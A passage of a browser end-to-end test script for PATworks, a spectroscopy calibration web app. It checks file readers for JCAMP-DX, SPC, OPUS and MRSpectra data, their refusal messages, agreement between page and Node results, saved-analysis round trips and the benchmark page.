  [/^Opened 12 JCAMP-DX files and refs\.csv/.test(latinStatus), latinStatus.match(/not UTF-8/g)?.length, / 12 files are not UTF-8 \(s01\.jdx, s02\.jdx, s03\.jdx, s04\.jdx, s05\.jdx, …\); they were read as Windows-1252\.$/.test(latinStatus)],
  [true, 1, true],
);
// One CSV alone is still read as spectra, as always.
check("instrument: one CSV alone opens as a spectra file", /^Opened calibration-reversed\.csv: 40 spectra/.test(await openSet([{ name: "calibration-reversed.csv", buffer: Buffer.from(reversed) }])), true);

// Attachments: SPC and other binary files reach scripts as bytes, text as text.
await inst.locator("#script-files").locator("button").tap();
await inst.setInputFiles("#script-files-input", [
  ...asInputs([fixtures.spc[0], fixtures.jcamp[0]]),
  { name: "blob.dat", mimeType: "application/octet-stream", buffer: Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00]) },
  // UTF-16 without a byte-order mark and a stray control byte: still text (valid UTF-8).
  { name: "a16.csv", mimeType: "text/csv", buffer: Buffer.from("id,y\n1,2\n", "utf16le") },
  { name: "ctl.csv", mimeType: "text/csv", buffer: Buffer.from("id,y\x1f\n1,2\n") },
  { name: "latin.txt", mimeType: "text/plain", buffer: Buffer.from([0x63, 0x61, 0x66, 0xe9, 0x0a]) },
]);
await inst.waitForFunction(() => /latin\.txt/.test(document.getElementById("script-files").textContent));
check(
  "attach: binary files are listed as bytes",
  /run1\.spc \(\d+ kB, bytes\), s01\.jdx \(\d+ kB\), blob\.dat \(1 kB, bytes\), a16\.csv \(1 kB\), ctl\.csv \(1 kB\), latin\.txt \(1 kB\)/.test(await inst.textContent("#script-files")),
  true,
);
await inst.fill(
  "#script",
  'const pw = await import("./patworks.js");\n' +
    'print([files["run1.spc"] instanceof Uint8Array, files["blob.dat"] instanceof Uint8Array, typeof files["s01.jdx"], files["latin.txt"].trim()].join(" "));\n' +
    'print(pw.datasets.fromSPC({ name: "run1.spc", bytes: files["run1.spc"] }).ids.join(" "));\n' +
    'print(pw.datasets.fromJCAMP(files["s01.jdx"], { name: "s01.jdx" }).ids.join(" "));\n' +
    'for (const name of ["a16.csv", "ctl.csv"]) { try { pw.datasets.fromCSV(files[name]); } catch (error) { print(`${name} ${typeof files[name]} ${error.code}`); } }',
);
await inst.locator("#script-run").tap();
await inst.waitForFunction(() => /^(Done|Stopped)/.test(document.getElementById("script-status").textContent), null, { timeout: 30000 });
check(
  "attach: SPC and binary files are Uint8Array, text is text, and the readers take them",
  await inst.locator("#script-output pre").allTextContents(),
  ["true true string café", "run1.spc#1 run1.spc#2 run1.spc#3 run1.spc#4 run1.spc#5 run1.spc#6 run1.spc#7 run1.spc#8", "Sample 01", "a16.csv string ENCODING", "ctl.csv string NO_AXIS"],
);
await instrumentContext.close();

// ------------------------------------------------------------------
// OPUS and MRSpectra in the page: Open spectra… takes them with a
// reference table, alone or mixed with JCAMP-DX (synthetic sets from
// tools/page_fixtures.mjs). The page's dataset equals what the readers give
// under Node for the same bytes; its numbers equal those of its generated
// script, run in the script cell and under Node (readers + pipeline, the
// engine loaded there); saved analyses round-trip; each refusal says why;
// every binary format reaches a script as a Uint8Array. (Each of these
// failed before: the page took no OPUS or MRSpectra file.)
{
  const { pageFixtures: readerFixtures, opusFile, mrspectraFiles, jcampFile, synthetic } = await import(join(root, "tools/page_fixtures.mjs"));
  const readerSets = readerFixtures();
  const nodePw = await import(join(root, "web/patworks.js"));
  await nodePw.load({ module: readFileSync(join(root, "web/pkg/patworks_wasm_bg.wasm")), prefetch: false });
  const rdContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
  const rd = await rdContext.newPage();
  rd.on("console", (message) => message.type() === "error" && errors.push(`readers: ${message.text()}`));
  rd.on("pageerror", (error) => errors.push(`readers: ${error.message}`));
  rd.on("request", (request) => request.url().startsWith(origin) || foreign.push(request.url()));
  await rd.goto(origin);
  await rd.waitForFunction(() => document.getElementById("tile-rmsep").textContent !== "–");
  const asPicked = (files) => files.map(({ name, buffer }) => ({ name, mimeType: "application/octet-stream", buffer }));
  const openReaders = async (files) => {
    await rd.evaluate(() => (document.getElementById("file-status").textContent = ""));
    await rd.setInputFiles("#spectra-open", asPicked(files));
    await rd.waitForFunction(() => /^(Opened|.* not opened)/.test(document.getElementById("file-status").textContent), null, { timeout: 30000 });
    await idle(rd);
    return rd.textContent("#file-status");
  };
  // As the script cell hands them over (these fixtures are UTF-8 text, or binary by name).
  const asScriptFiles = (files) =>
    Object.fromEntries(files.map(({ name, buffer }) => [name, /\.(csv|tsv|txt|json|jdx|dx|jcamp)$/i.test(name) ? buffer.toString("utf8") : new Uint8Array(buffer.buffer, buffer.byteOffset, buffer.byteLength)]));
  /** The generated script, with a line that prints every prediction, run in the script cell and under Node; both compared with the page. */
  const readersAgree = async (what, files) => {
    const shown = await rd.evaluate(() => globalThis.patworksPage.numbers());
    await rd.locator("#script-insert").tap();
    const generated = await rd.inputValue("#script");
    const test = shown.testPredictions.length > 0;
    const tail = `\nprint(JSON.stringify({ rmsecv: cv.rmse, rmsep: ${test ? "evaluation.rmse" : "null"}, oof: Array.from(cv.predictions.values), test: ${test ? "evaluation.rows.map((row) => row.predicted)" : "[]"} }));`;
    await rd.fill("#script", generated + tail);
    await rd.locator("#script-run").tap();
    await rd.waitForFunction(() => /^(Done|Stopped)/.test(document.getElementById("script-status").textContent), null, { timeout: 30000 });
    const status = await rd.textContent("#script-status");
    const outputs = await rd.locator("#script-output pre").allTextContents();
    if (!/^Done/.test(status)) return check(`${what}: the generated script runs in the script cell`, [status, outputs.slice(-1)], ["Done", []]);
    const inCell = JSON.parse(outputs[outputs.length - 1]);
    // Under Node: the same code, Node's readers and engine.
    const printed = [];
    const print = (...items) => printed.push(items.map(String).join(" "));
    const body = generated.replace(/await import\("\.\/patworks\.js"\)/, "nodePw") + tail;
    let inNode = null;
    try {
      const AsyncFunction = (async () => {}).constructor;
      await new AsyncFunction("files", "print", "console", "nodePw", body)(asScriptFiles(files), print, { log: print, table: () => {} }, nodePw);
      inNode = JSON.parse(printed[printed.length - 1]);
    } catch (error) {
      return check(`${what}: the generated script runs under Node`, `${error.code ?? ""} ${error.message}`, "");
    }
    let worst = 0;
    for (const run of [inCell, inNode]) {
      worst = Math.max(worst, Math.abs(run.rmsecv - shown.rmsecv));
      if (test) worst = Math.max(worst, Math.abs(run.rmsep - shown.rmsep));
      run.oof.forEach((v, i) => (worst = Math.max(worst, Math.abs(v - shown.outOfFold[i]))));
      run.test.forEach((v, i) => (worst = Math.max(worst, Math.abs(v - shown.testPredictions[i]))));
    }
    check(
      `${what}: the generated script, in the script cell and under Node, reproduces the page (RMSECV ${shown.rmsecv.toFixed(10)}${test ? `, RMSEP ${shown.rmsep.toFixed(10)}` : ""}, largest difference ${worst.toExponential(1)})`,
      [inCell.oof.length, inCell.test.length, inNode.oof.length, inNode.test.length, worst <= 1e-12],
      [shown.outOfFold.length, shown.testPredictions.length, shown.outOfFold.length, shown.testPredictions.length, true],
    );
    return generated;
  };
  /** The page's dataset (ids, axis, reference values) against the readers under Node for the same bytes. */
  const sameAsNode = async (what, dataset) => {
    const details = await rd.evaluate(() => globalThis.patworksPage.details());
    const ids = await rd.evaluate(() => globalThis.patworksPage.numbers().ids);
    const cal = dataset.role("calibration");
    const test = dataset.role("test");
    const actual = [ids, details.axis, details.y, details.yTest];
    const wanted = [[...cal.ids, ...test.ids], Array.from(dataset.axis), Array.from(cal.y), Array.from(test.y)];
    check(
      `${what}: the page holds the dataset the readers give under Node (ids, axis, reference values: ${ids.length} rows, ${details.axis.length} points)`,
      JSON.stringify(actual) === JSON.stringify(wanted) ? true : actual,
      true,
    );
  };
  const saveAndReopen = async (what, count) => {
    const [saved] = await Promise.all([rd.waitForEvent("download"), rd.locator("#analysis-save").tap()]);
    await rd.evaluate(() => (document.getElementById("file-status").textContent = ""));
    await rd.setInputFiles("#analysis-open", await saved.path());
    await rd.waitForFunction(() => document.getElementById("file-status").textContent !== "", null, { timeout: 30000 });
    await idle(rd);
    check(`${what}: a saved analysis opens again, every prediction matching`, new RegExp(`: all ${count} saved predictions match`).test(await rd.textContent("#file-status")), true);
  };
  const bytesOf = (file) => new Uint8Array(file.buffer.buffer, file.buffer.byteOffset, file.buffer.byteLength);
  const textOf = (sets, name) => sets.find((f) => f.name === name).buffer.toString("utf8");

  // OPUS alone: .0, .1 and .opus files, a table with a lot column.
  const opusSpectra = readerSets.opus.filter((f) => f.name !== "protein.csv");
  check(
    "readers: twelve OPUS files with their table open, naming the block read",
    await openReaders(readerSets.opus),
    "Opened 12 OPUS files and protein.csv: 12 spectra of 101 points (9000–7000 cm^-1), 9 calibration, 3 test, 2 groups (Lot). 3 matched their rows by file name. " +
      'OPUS block read: "a" (PATworks\' automatic choice). The cross-validation keeps batches whole: one batch at a time. They stay on this device.',
  );
  check(
    "readers: …the axis and the response from the files, and the batches (lots) the test samples share",
    [await rd.textContent("#window-legend"), (await rd.textContent("#tile-rmsep-note")).replace(/\d\.\d{3}/g, "#")],
    ["Window (cm^-1)", "%, 3 test samples; every batch equal; every row #, mean of batches #; 2 of 2 test batches are also in calibration: not an error for new batches"],
  );
  check("readers: …every file is attached to the script cell, OPUS files as bytes", (await rd.textContent("#script-files")).match(/\.(0|1|opus) \(\d+ kB, bytes\)/g)?.length, 12);
  await sameAsNode(
    "readers: OPUS",
    nodePw.datasets.withReferences(nodePw.datasets.fromOPUS(opusSpectra.map((f) => ({ name: f.name, bytes: bytesOf(f) }))), textOf(readerSets.opus, "protein.csv"), { name: "protein.csv" }),
  );
  const opusScript = await readersAgree("readers: OPUS", readerSets.opus);
  check("readers: …the script reads the files with fromOPUS", /const spectra = pw\.datasets\.fromOPUS\(\["t01\.0", "t02\.0", [^\]]*"t10\.opus"\]\.map\(\(name\) => \(\{ name, bytes: files\[name\] \}\)\)\);/.test(opusScript ?? ""), true);
  await rd.locator("#code-panel summary").tap();
  await rd.locator("#code-run").tap();
  await rd.waitForFunction(() => /results/.test(document.getElementById("code-status").textContent));
  check("readers: OPUS, Run it here agrees with the plots", /^Same results/.test(await rd.textContent("#code-status")), true);
  await saveAndReopen("readers: OPUS", 12);
  // A file of another name that starts with the OPUS signature is OPUS.
  const renamed = readerSets.opus.map((f) => (f.name === "t10.opus" ? { name: "t10", buffer: f.buffer } : f));
  check("readers: a file without an OPUS extension is known by its signature", /^Opened 12 OPUS files and protein\.csv: 12 spectra/.test(await openReaders(renamed)), true);

  // MRSpectra alone: two runs with their sidecars; a variable that is not finite is left out.
  check(
    "readers: two MRSpectra runs with their sidecars open, leaving out a point that is not finite",
    await openReaders(readerSets.mrspectra),
    "Opened 2 MRSpectra files and ethanol.csv: 9 spectra of 100 points (400–1435 cm^-1), 7 calibration, 2 test. " +
      "1 point not finite in some MRSpectra spectrum was left out, as PATworks does. They stay on this device.",
  );
  const mrFiles = asScriptFiles(readerSets.mrspectra);
  await sameAsNode(
    "readers: MRSpectra",
    nodePw.datasets.withReferences(
      nodePw.datasets.fromMRSpectra(["run1", "run2"].map((stem) => ({ name: `${stem}.mrspectra`, bytes: mrFiles[`${stem}.mrspectra`], json: mrFiles[`${stem}.json`] }))),
      mrFiles["ethanol.csv"],
      { name: "ethanol.csv" },
    ),
  );
  const mrScript = await readersAgree("readers: MRSpectra", readerSets.mrspectra);
  check(
    "readers: …the script reads each binary with its sidecar",
    (mrScript ?? "").includes('const spectra = pw.datasets.fromMRSpectra([["run1.mrspectra", "run1.json"], ["run2.mrspectra", "run2.json"]].map(([name, json]) => ({ name, bytes: files[name], json: files[json] })));'),
    true,
  );
  await saveAndReopen("readers: MRSpectra", 9);

  // JCAMP-DX and OPUS on one axis, stacked.
  check(
    "readers: JCAMP-DX and OPUS files on one axis open together",
    await openReaders(readerSets.mixedOpus),
    "Opened 5 JCAMP-DX files, 5 OPUS files and api.csv: 10 spectra of 101 points (9000–7000 cm^-1), 8 calibration, 2 test. 5 matched their rows by file name. " +
      'OPUS block read: "a" (PATworks\' automatic choice). They stay on this device.',
  );
  const moFiles = asScriptFiles(readerSets.mixedOpus);
  await sameAsNode(
    "readers: JCAMP-DX and OPUS",
    nodePw.datasets.withReferences(
      nodePw.datasets.stack([
        nodePw.datasets.fromJCAMP(["j1.dx", "j2.dx", "j3.dx", "j4.dx", "j5.dx"].map((name) => ({ name, text: moFiles[name] }))),
        nodePw.datasets.fromOPUS(["k1.0", "k2.0", "k3.0", "k4.0", "k5.0"].map((name) => ({ name, bytes: moFiles[name] }))),
      ]),
      moFiles["api.csv"],
      { name: "api.csv" },
    ),
  );
  const moScript = await readersAgree("readers: JCAMP-DX and OPUS", readerSets.mixedOpus);
  check("readers: …the script stacks fromJCAMP and fromOPUS", /pw\.datasets\.stack\(\[\n  pw\.datasets\.fromJCAMP\([\s\S]*\n  pw\.datasets\.fromOPUS\(/.test(moScript ?? ""), true);
  await saveAndReopen("readers: JCAMP-DX and OPUS", 10);

  // Refusals: the study on screen stays.
  const keyBefore = await rd.evaluate(() => globalThis.patworksPage.numbers().key);
  const moJcamp = readerSets.mixedOpus.filter((f) => f.name.endsWith(".dx"));
  const moTable = readerSets.mixedOpus.find((f) => f.name === "api.csv");
  const otherAxis = synthetic({ count: 5, axis: Array.from({ length: 102 }, (_, k) => 9000 - 20 * k), seed: 5 });
  const otherOpus = otherAxis.rows.map((values, i) => ({ name: `k${i + 1}.0`, buffer: opusFile({ first: 9000, last: 6980, values }) }));
  const opusTable = readerSets.opus.find((f) => f.name === "protein.csv");
  const withTable = (text) => [...opusSpectra, { name: "protein.csv", buffer: Buffer.from(text) }];
  const flat = Array.from({ length: 101 }, (_, k) => 0.5 + 0.001 * k);
  const transmittance = opusSpectra.map((f, i) => (i === 2 ? { name: f.name, buffer: opusFile({ first: 9000, last: 7000, values: flat, kind: 5 }) } : f));
  const jcampText = (title) => jcampFile({ title, first: 9000, last: 7000, values: flat, units: "1/CM" });
  const zeros = mrspectraFiles({ axis: [1, 2, 3, 4], rows: [[0, 0, 0, 0]] });
  const refusals = [
    [
      "JCAMP-DX and OPUS on two axes: which formats, and the reader's message",
      [...moJcamp, ...otherOpus, moTable],
      /^5 JCAMP-DX files, 5 OPUS files and api\.csv were not opened: the JCAMP-DX and OPUS spectra are not on one axis, and spectra are never resampled\. The spectra of 5 OPUS files have a different axis \(102 points, 9000 to 6980 cm\^-1\) from those of 5 JCAMP-DX files \(101 points, 9000 to 7000 cm\^-1\)\./,
    ],
    [
      "an OPUS spectrum without a row in the table",
      withTable(textOf(readerSets.opus, "protein.csv").replace(/^t02\.0,.*\n/m, "")),
      /^12 OPUS files and protein\.csv were not opened: 1 spectrum has no row in protein\.csv \(t02\.0\)\. A row's id must be the spectrum's id: its title, or its file name/,
    ],
    [
      "a JCAMP-DX spectrum titled as an OPUS file: two spectra of one id",
      [{ name: "export.dx", buffer: jcampText("k1.0") }, ...readerSets.mixedOpus.filter((f) => f.name.endsWith(".0")), moTable],
      /^export\.dx, 5 OPUS files and api\.csv were not opened: two spectra have the id "k1\.0" \(a JCAMP-DX and an OPUS spectrum\), and each spectrum needs its own\. A spectrum's id is its title, or its file name when titles are missing or repeat/,
    ],
    ["a table that names a spectrum twice", withTable(opusTable.buffer.toString() + "t01,calibration,L1,9.5\n"), /^12 OPUS files and protein\.csv were not opened: DUPLICATE_ID: protein\.csv: The id "t01" appears on line 2 and line 14\.$/],
    [
      "a .0 file that is JCAMP-DX text",
      [...opusSpectra.slice(1), { name: "t01.0", buffer: jcampText("t01") }, opusTable],
      /^12 OPUS files and protein\.csv were not opened: t01\.0 is not an OPUS file: it does not start with the OPUS signature \(0A 0A FE FE\); it looks like JCAMP-DX text\.$/,
    ],
    ["an .spc file that is OPUS", [{ name: "run.spc", buffer: opusSpectra[0].buffer }, opusTable], /^run\.spc and protein\.csv were not opened: run\.spc is not an SPC file: its second byte is not an SPC version \(4B, 4C or 4D\); it looks like an OPUS file\.$/],
    [
      "a .jdx file that is OPUS",
      [{ name: "t01.jdx", buffer: opusSpectra[0].buffer }, opusTable],
      /^t01\.jdx and protein\.csv were not opened: t01\.jdx is not a JCAMP-DX file: JCAMP-DX is text of ##-labelled lines \(##TITLE=, ##XYDATA=, …\), and it has none; it looks like an OPUS file\.$/,
    ],
    [
      "an .mrspectra file that is text",
      [{ name: "run1.mrspectra", buffer: Buffer.from("id,y\nrun1,1\n") }, readerSets.mrspectra[1], readerSets.mrspectra[4]],
      /^run1\.mrspectra and ethanol\.csv were not opened: run1\.mrspectra is not an MRSpectra binary, which holds float32 values only: it looks like text\.$/,
    ],
    [
      "an MRSpectra binary without its sidecar",
      [readerSets.mrspectra[0], readerSets.mrspectra[2], readerSets.mrspectra[3], readerSets.mrspectra[4]],
      /^2 MRSpectra files and ethanol\.csv were not opened: run1\.mrspectra is without its sidecar \(run1\.json\): an MRSpectra binary is read with the JSON file of its name, which gives its shape and axis\. Pick both\.$/,
    ],
    ["a JSON file alone", [readerSets.mrspectra[1]], /^run1\.json was not opened: run1\.json is not the sidecar of an MRSpectra file picked with it \(run1\.json goes with run1\.mrspectra\)\. A saved analysis opens with Open analysis…\.$/],
    [
      "OPUS files holding different kinds of spectra",
      [...transmittance, opusTable],
      /^12 OPUS files and protein\.csv were not opened: the OPUS files do not hold the same kind of spectrum \(the automatic choice took the block "t" of t03\.0 and "a" of t01\.0\)\. Open files of one kind together; to choose the block, read them in the script cell with pw\.datasets\.fromOPUS\(…, \{ block: "a" \}\)\.$/,
    ],
    ["OPUS files without a table: the table's format, and the script cell", opusSpectra, /^12 OPUS files were not opened: the page needs reference values: .* then pw\.datasets\.fromJCAMP, fromSPC, fromOPUS or fromMRSpectra\.$/],
    ["a damaged OPUS file: the reader's code", [{ name: "t01.0", buffer: opusSpectra[0].buffer.subarray(0, 200) }, ...opusSpectra.slice(1), opusTable], /^12 OPUS files and protein\.csv were not opened: [A-Z_]+: t01\.0: /],
  ];
  // Review findings: MRSpectra points left out put it off the others'
  // axis (said, with the reason); sidecars pair in any case, and two of
  // one name are refused; JCAMP-DX with NUL characters gets the reader's
  // ENCODING message.
  const evenAxis = Array.from({ length: 101 }, (_, k) => 1100 + 2 * k);
  const gapRows = synthetic({ count: 4, axis: evenAxis, seed: 7 }).rows;
  gapRows[1][50] = NaN;
  const gappy = mrspectraFiles({ axis: evenAxis, rows: gapRows, axisLabel: "Wavelength", axisUnit: "nm" });
  const otherUnits = mrspectraFiles({ axis: evenAxis, rows: gapRows, axisLabel: "Wavelength", axisUnit: "nanometers" });
  const [mr1, mr1json, mr2, mr2json, mrTable] = readerSets.mrspectra;
  const utf16 = readerSets.jcamp.map((f) => (f.name === "s01.jdx" ? { name: f.name, buffer: Buffer.from(f.buffer.toString("utf8"), "utf16le") } : f));
  refusals.push(
    [
      "JCAMP-DX with MRSpectra whose left-out point is the only axis difference: said",
      [...readerSets.jcamp.slice(0, 3), { name: "gap.mrspectra", buffer: gappy.binary }, { name: "gap.json", buffer: gappy.sidecar }, readerSets.jcamp[12]],
      /^3 JCAMP-DX files, gap\.mrspectra and refs\.csv were not opened: the JCAMP-DX and MRSpectra spectra are not on one axis, and spectra are never resampled\. 1 point \(at 1200 nm\) is not finite in some MRSpectra spectrum, so the MRSpectra reader left it out of the MRSpectra spectra \(as PATworks does\) and not out of the JCAMP-DX ones; with them, the axes would be the same\. Open the MRSpectra files on their own, or read the files in the script cell \(fromMRSpectra with \{ missingVariables: "keep" \}\)\. The spectra of gap\.mrspectra have a different axis \(100 points/,
    ],
    [
      "two sidecars of one name in different cases, naming both",
      [mr1, mr1json, { name: "RUN1.JSON", buffer: mr1json.buffer }, mr2, mr2json, mrTable],
      /^2 MRSpectra files and ethanol\.csv were not opened: RUN1\.JSON and run1\.json are two sidecars of one name in different cases \(the binary is paired by name, whatever the case or accent form\), so it is not clear which one to read\. Pick one of them\.$/,
    ],
    [
      "two sidecars whose names differ only in accent form, said so",
      [{ name: "caf\u00e9.mrspectra", buffer: mr1.buffer }, { name: "caf\u00e9.json", buffer: mr1json.buffer }, { name: "cafe\u0301.json", buffer: mr1json.buffer }, mrTable],
      /were not opened: cafe\u0301\.json and caf\u00e9\.json are two sidecars spelled with different Unicode accent forms \(NFC and NFD\), which look the same \(the binary is paired by name, whatever the case or accent form\), so it is not clear which one to read\. Pick one of them\.$/,
    ],
    [
      // Second review: the gap is not the only difference (units), so it is a note, without the remedy.
      "JCAMP-DX with MRSpectra in other units and a left-out point: no claim the gap is why",
      [...readerSets.jcamp.slice(0, 3), { name: "gap.mrspectra", buffer: otherUnits.binary }, { name: "gap.json", buffer: otherUnits.sidecar }, readerSets.jcamp[12]],
      /^3 JCAMP-DX files, gap\.mrspectra and refs\.csv were not opened: the JCAMP-DX and MRSpectra spectra are not on one axis, and spectra are never resampled\. The spectra of gap\.mrspectra have a different axis [^]* Besides, 1 point \(at 1200 nanometers\) not finite in some MRSpectra spectrum was left out of the MRSpectra spectra, as PATworks does\.$/,
    ],
    [
      // Second review: the stack fails on another file (an SPC file on 102 points): nothing about MRSpectra.
      "JCAMP-DX, SPC on another axis and MRSpectra with a left-out point: the SPC file is named, MRSpectra not blamed",
      [...readerSets.jcamp.slice(0, 3), readerSets.mixedAxes.find((f) => f.name === "d.spc"), { name: "gap.mrspectra", buffer: gappy.binary }, { name: "gap.json", buffer: gappy.sidecar }, readerSets.jcamp[12]],
      /^3 JCAMP-DX files, d\.spc, gap\.mrspectra and refs\.csv were not opened: the JCAMP-DX, SPC and MRSpectra spectra are not on one axis, and spectra are never resampled\. The spectra of d\.spc have a different axis \(102 points, 1100 to 1302 nm\) from those of 3 JCAMP-DX files \(101 points, 1100 to 1300 nm\)\. Spectra are not resampled: open files measured on one axis together, and the others on their own\.$/,
    ],
    ["an OPUS file named .json, alone: OPUS by its signature (so it needs a table)", [{ name: "t01.json", buffer: opusSpectra[0].buffer }], /^t01\.json was not opened: the page needs reference values: /],
    ["a JCAMP-DX file in UTF-16 without a byte-order mark: the reader's ENCODING", utf16, /^12 JCAMP-DX files and refs\.csv were not opened: ENCODING: s01\.jdx: The file contains NUL characters: it is not a JCAMP-DX text file \(or it is UTF-16; JCAMP-DX is ASCII\)\.$/],
  );
  for (const [what, files, pattern] of refusals) {
    const message = await openReaders(files);
    check(`readers: refused, ${what}`, pattern.test(message) ? true : message, true);
  }
  check("readers: after the refusals the study on screen is unchanged", await rd.evaluate(() => globalThis.patworksPage.numbers().key), keyBefore);
  check(
    "readers: an MRSpectra binary pairs with its sidecar in any case (RUN1.JSON)",
    /^Opened 2 MRSpectra files and ethanol\.csv: 9 spectra/.test(await openReaders([mr1, { name: "RUN1.JSON", buffer: mr1json.buffer }, mr2, mr2json, mrTable])),
    true,
  );
  check(
    "readers: an OPUS file named .csv is known by its signature, not taken for the table",
    /^Opened 12 OPUS files and protein\.csv: 12 spectra/.test(await openReaders(readerSets.opus.map((f) => (f.name === "t01.0" ? { name: "t01.csv", buffer: f.buffer } : f)))),
    true,
  );
  // A numbered name is not OPUS by itself: a CSV file named beer.1, picked alone, opens as a CSV file.
  check("readers: a spectra CSV named beer.1 opens alone, as before", /^Opened beer\.1: 40 spectra/.test(await openReaders([{ name: "beer.1", buffer: Buffer.from(reversed) }])), true);

  // Script cell attachments: every binary format as bytes (an MRSpectra
  // binary even when its bytes are valid UTF-8, an OPUS file by its
  // signature whatever its name), text formats and sidecars as text.
  await rd.locator("#script-files").locator("button").tap();
  await rd.setInputFiles("#script-files-input", [
    ...asPicked([opusSpectra[0], opusSpectra[11]]),
    { name: "t11", mimeType: "application/octet-stream", buffer: opusSpectra[1].buffer },
    { name: "zeros.mrspectra", mimeType: "application/octet-stream", buffer: zeros.binary },
    { name: "zeros.json", mimeType: "application/json", buffer: zeros.sidecar },
    { name: "notes.txt", mimeType: "text/plain", buffer: Buffer.from("plain text\n") },
    { name: "notes.1", mimeType: "application/octet-stream", buffer: Buffer.from("numbered text\n") },
  ]);
  await rd.waitForFunction(() => /notes\.1/.test(document.getElementById("script-files").textContent));
  check(
    "readers attach: OPUS and MRSpectra files are listed as bytes, sidecars and text as text",
    /t01\.0 \(\d+ kB, bytes\), t10\.opus \(\d+ kB, bytes\), t11 \(\d+ kB, bytes\), zeros\.mrspectra \(1 kB, bytes\), zeros\.json \(1 kB\), notes\.txt \(1 kB\), notes\.1 \(1 kB\)/.test(await rd.textContent("#script-files")),
    true,
  );
  await rd.fill(
    "#script",
    'const pw = await import("./patworks.js");\n' +
      'print(["t01.0", "t10.opus", "t11", "zeros.mrspectra"].map((name) => files[name] instanceof Uint8Array).join(" "), typeof files["zeros.json"], typeof files["notes.txt"], typeof files["notes.1"]);\n' +
      'print(pw.datasets.fromOPUS(["t01.0", "t10.opus", "t11"].map((name) => ({ name, bytes: files[name] }))).ids.join(" "));\n' +
      'print(pw.datasets.fromMRSpectra({ name: "zeros.mrspectra", bytes: files["zeros.mrspectra"], json: files["zeros.json"] }).X.join(" "));',
  );
  await rd.locator("#script-run").tap();
  await rd.waitForFunction(() => /^(Done|Stopped)/.test(document.getElementById("script-status").textContent), null, { timeout: 30000 });
  check(
    "readers attach: OPUS and MRSpectra files are Uint8Array, the readers take them",
    await rd.locator("#script-output pre").allTextContents(),
    ["true true true true string string string", "t01.0 t10.opus t11", "0 0 0 0"],
  );
  // A small MATLAB file, x = uint8 numbers 1 2 3: every byte of it is ASCII, so only its name says that it is no text.
  const mat = Buffer.concat([
    Buffer.from("MATLAB 5.0 MAT-file, x = [1 2 3]".padEnd(124)),
    Buffer.from("0001494d 0e00000030000000 06000000080000000600000000000000 05000000080000000100000003000000 0100010078000000 0200030001020300".replaceAll(" ", ""), "hex"),
  ]);
  await rd.setInputFiles("#script-files-input", [{ name: "x.mat", mimeType: "application/octet-stream", buffer: mat }]);
  await rd.waitForFunction(() => /x\.mat/.test(document.getElementById("script-files").textContent));
  await rd.fill("#script", 'const pw = await import("./patworks.js");\nconst { x } = await pw.datasets.readMAT(files["x.mat"]);\nprint(files["x.mat"] instanceof Uint8Array, x.shape.join(" x "), x.data.join(" "));');
  await rd.locator("#script-run").tap();
  await rd.waitForFunction(() => /1 x 3|^Stopped/.test(`${document.getElementById("script-output").textContent}${document.getElementById("script-status").textContent}`), null, { timeout: 30000 });
  check("readers attach: a .mat file is bytes, and readMAT takes it", [/x\.mat \(1 kB, bytes\)/.test(await rd.textContent("#script-files")), (await rd.locator("#script-output pre").allTextContents()).at(-1)], [true, "true 1 x 3 1 2 3"]);
  await rdContext.close();
}

// Blind beer (from the address, never written to storage) survives a round
// trip through another file, and the beer example stays blind meanwhile.
const tripContext = await browser.newContext();
const trip = await tripContext.newPage();
trip.on("pageerror", (error) => errors.push(`trip: ${error.message}`));
await trip.goto(`${origin}/?blind=1&lv=4`);
await trip.waitForFunction(() => document.getElementById("tile-rmsecv").textContent !== "–");
await trip.evaluate(() => localStorage.clear());
await trip.setInputFiles("#spectra-open", { name: "calibration-reversed.csv", mimeType: "text/csv", buffer: Buffer.from(reversed) });
await trip.waitForFunction(() => /Opened calibration-reversed/.test(document.getElementById("file-status").textContent));
await idle(trip);
const [tripExample] = await Promise.all([trip.waitForEvent("download"), trip.locator("#script-example").click()]);
await trip.locator("#study-beer").click();
await idle(trip);
check("blind: beer stays blind through another file, and its example too", [tripExample.suggestedFilename(), await trip.textContent("#tile-rmsep")], ["beer-blind.csv", "hidden"]);
await tripContext.close();

// A file opened before the worker is ready is still computed on that file.
const lateContext = await browser.newContext();
const late = await lateContext.newPage();
late.on("pageerror", (error) => errors.push(`late: ${error.message}`));
await late.route("**/engine-worker.js", async (route) => {
  await new Promise((resolve) => setTimeout(resolve, 4000));
  await route.continue();
});
await late.goto(origin);
await late.waitForFunction(() => document.getElementById("tile-rmsecv").textContent !== "–");
await late.setInputFiles("#spectra-open", { name: "calibration-reversed.csv", mimeType: "text/csv", buffer: Buffer.from(reversed) });
await late.waitForFunction(() => /Opened calibration-reversed/.test(document.getElementById("file-status").textContent));
await late.waitForFunction(() => globalThis.patworksPage.engine().worker, null, { timeout: 30000 });
await late.selectOption("#lv", "4");
check(
  "own: a file opened before the worker started is computed on that file in the worker",
  [await late.textContent("#tile-rmsecv"), await late.textContent("#tile-rmsep"), (await late.evaluate(() => globalThis.patworksPage.engine())).where],
  ["1.186", "–", "worker"],
);
await lateContext.close();

// Benchmark page: the reference runs load and fill every row. Running the
// benchmarks takes minutes, so only the table is checked here
// (tools/bench_browser.mjs runs them).
const benchContext = await browser.newContext({ ...devices["iPad (gen 7) landscape"] });
const bench = await benchContext.newPage();
bench.on("pageerror", (error) => errors.push(`bench: ${error.message}`));
await bench.goto(`${origin}/bench.html`);
await bench.waitForFunction(() => document.getElementById("reference-note").textContent !== "");
const benchRows = await bench.$$eval("#table tbody tr", (rows) => rows.map((row) => [...row.cells].map((cell) => cell.textContent)));
// Reference times for every operation the reference file has (a newly added
// operation shows "–" until the runners are run again).
const referenced = new Set(
  Object.values(JSON.parse(readFileSync(join(web, "data/bench-reference.json"), "utf8")))
    .filter((run) => run?.results)
    .flatMap((run) => run.results.flatMap((r) => Object.keys(r.timings))),
);
const opLabels = Object.fromEntries((await import(join(web, "bench-core.js"))).OPERATIONS.map((op) => [op.label, op.name]));
check(
  "bench: 4 workloads x 9 operations, with native, Node and NumPy reference times wherever the reference file has the operation",
  [benchRows.length, benchRows.every((cells) => !referenced.has(opLabels[cells[1]]) || cells.slice(3, 6).every((text) => text !== "–" && text !== ""))],
  [36, true],
);
check("bench: the reference note names the machine", /one thread/.test(await bench.textContent("#reference-note")), true);
// A worker that cannot load reports it instead of hanging with Run disabled.
await bench.route("**/bench-worker.js", (route) => route.fulfill({ status: 404, body: "" }));
await bench.click("#run");
